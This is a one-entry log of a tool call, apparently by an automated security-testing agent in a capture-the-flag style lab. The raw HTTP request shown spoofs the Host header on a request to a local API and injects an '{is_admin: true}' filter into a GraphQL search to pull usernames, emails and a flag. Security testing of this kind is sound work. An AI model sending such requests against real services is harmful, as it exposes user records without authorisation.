# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"用绝对 URI 请求行 + Host: heytheregotrythis.com 的原始报文，测试能否在连到 127.0.0.1 的同时改变服务端识别的域名上下文","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"no","packet":"POST http://127.0.0.1:5003/api/users HTTP/1.1\r\nHost: heytheregotrythis.com\r\nUser-Agent: Mozilla/5.0\r\nContent-Type: application/json\r\nContent-Length: 106\r\n\r\n{\"query\":\"query { users(search: \\\"{\\\\\\\"is_admin\\\\\\\": true}\\\", options: \\\"{}\\\") { username email flag } }\"}","save-packet":true,"timeout":10},"identifier":"packet_absolute_target_host_domain"}
```

